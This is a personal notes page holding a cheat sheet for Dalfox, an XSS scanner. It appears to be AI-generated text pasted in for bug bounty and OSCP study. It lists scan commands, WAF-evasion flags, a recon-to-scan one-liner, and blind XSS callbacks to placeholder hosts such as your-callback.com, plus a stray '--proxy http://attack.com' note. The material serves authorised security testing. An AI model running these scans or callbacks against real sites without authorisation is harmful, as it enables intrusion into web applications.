# Dalfox
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]

Here is a comprehensive, structured **Dalfox Cheat Sheet** based on the blog post and expanded with best practices for bug bounty and penetration testing. It is formatted to match your preferred **OSCP MASTER CHECKLIST** style for seamless integration into your field manual.

---

> [!TLDR]
> **Dalfox** is a powerful, open-source, Go-based XSS scanner designed for automation, parameter analysis, and vulnerability verification [[1]]. It excels in bug bounty workflows by supporting reflected, stored, DOM, and Blind XSS detection, complete with built-in WAF evasion techniques and massive scanning pipeline integration [[13]].

---

### [!MISSION] Automate & Verify XSS
The goal is to rapidly identify, verify, and report Cross-Site Scripting (XSS) vulnerabilities across single targets or massive URL lists while minimizing false positives and bypassing basic filters.

---

### [!CHECK] Installation & Setup
- **Via Go (Recommended)**: Ensures you always have the latest version with the newest payloads.
  ```bash
  go install github.com/hahwul/dalfox/v2@latest
  ```
- **Verify Installation**: 
  ```bash
  dalfox --version
  ```

---

### [!EXAMPLE] Core Scanning Commands
- **Single URL Scan**: Analyze a specific endpoint and its parameters.
  ```bash
  dalfox url "https://target.com/search.php?q=test"
  ```
- **File Input (Multiple URLs)**: Scan a pre-compiled list of URLs with parameters.
  ```bash
  dalfox file urls.txt
  ```
- **Piped Input (Chaining)**: Ideal for combining with reconnaissance tools like `gau`, `waybackurls`, or `katana`.
  ```bash
  cat urls.txt | dalfox pipe
  # OR
  gau target.com | dalfox pipe
  ```

---

### [!ATTENTION] Advanced Flags & Tuning
- **Blind XSS**: Point Dalfox to your custom XSS hunter or callback server for out-of-band detection.
  ```bash
  dalfox url "https://target.com/profile" --blind https://your-callback.xss.ht
  ```
- **WAF Evasion**: Enable advanced payload mutations (encoding, case-swapping, alternative events) to bypass Web Application Firewalls [[15]].
  ```bash
  dalfox url "https://target.com/?q=test" --waf-evasion
  ```
- **Deep DOM XSS**: Force deeper analysis of client-side JavaScript sinks and modern DOM-based vulnerabilities.
  ```bash
  dalfox url "https://target.com/app" --deep-domxss
  ```
- **Proxy Integration**: Route traffic through Burp Suite for manual verification and history tracking.
  ```bash
  dalfox url "https://target.com/?q=test" --proxy http://127.0.0.1:8080
  ```
- **Rate Limiting**: Add a delay (in milliseconds) between requests to avoid IP bans or WAF triggers.
  ```bash
  dalfox file urls.txt --delay 200
  ```
- **Lightweight Scanning**: Generate Proof of Concept only, skipping heavy payload lists to save time and bandwidth.
  ```bash
  dalfox url "https://target.com/?q=test" --only-poc
  ```

---

### [!SUCCESS] Output & Automation
- **Save Results**: Export findings in structured formats for easy reporting or parsing.
  ```bash
  dalfox file urls.txt --format json -o results.json
  # Supports: txt, json, csv, html
  ```
- **Found Action**: Trigger a system notification, script, or webhook the exact moment an XSS is verified.
  ```bash
  dalfox url "https://target.com/?q=test" --found-action 'notify-send "XSS Found!"'
  ```

---

> [!WARNING] Common Pitfalls & Dangers
> - **[!DANGER] Aggressive Scanning**: Running Dalfox on production environments without `--delay` can trigger WAF blocks, IP bans, or inadvertently disrupt services. Always respect scope and rate limits.
> - **False Positives**: While Dalfox uses smart verification, *always* manually verify the generated PoC in the browser or via Burp Repeater before submitting a bug bounty report.
> - **Blind XSS Patience**: Blind XSS payloads rely on an administrator or victim triggering the payload (e.g., viewing a support ticket). Do not expect instant results; monitor your callback server over days or weeks.

---

> [!QUESTION] How does Dalfox compare to older tools?
> Unlike legacy tools that only check for basic reflected XSS, Dalfox actively analyzes parameters, tests modern DOM sinks, and supports out-of-band (Blind) XSS detection natively, making it far more effective in modern web applications [[13]].

---

> [!DONE] Next Steps for Your Field Manual
> 1. Save this cheat sheet to your `Web Exploitation` directory.
> 2. **Practice the Ultimate Bug Bounty One-Liner**:
>    ```bash
>    subfinder -d target.com | httpx -silent | katana -silent | dalfox pipe --blind https://your-callback.com --waf-evasion
>    ```
> 3. Let me know if you want to expand this section with specific WAF bypass payload examples or integrate it with your existing HTB Active Directory/Web notes!

> [!NOTE] proxy it through burp to find payload that works especially for blind xss
```
> --proxy http://attack.com
```

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]
